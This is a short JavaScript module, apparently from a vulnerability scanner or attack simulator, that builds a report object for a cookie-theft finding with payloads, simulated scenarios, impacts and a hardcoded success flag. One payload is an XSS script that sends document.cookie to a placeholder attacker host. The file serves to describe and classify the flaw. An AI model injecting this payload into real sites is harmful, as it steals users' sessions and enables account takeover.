module.exports = function cookieTheftAttack(issue) {
  return {
    type: "COOKIE_THEFT",
    source: issue.source || "cookie",
    payloads: [
      "<script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>",
      "XSS payload that reads document.cookie",
      "Session cookie theft over unencrypted traffic"
    ],
    simulations: [
      "Session hijacking through XSS",
      "Cookie interception on insecure transport",
      "Account takeover with stolen session data"
    ],
    impact: [
      "Session hijacking",
      "Account takeover",
      "Unauthorized access"
    ],
    attackVector: "DOM",
    exploitExample: "Inject script to read document.cookie when HttpOnly is missing.",
    requiresUserInteraction: true,
    success: true,
    severity: issue.severity || "High",
    confidence: issue.confidence || 0.87
  };
};
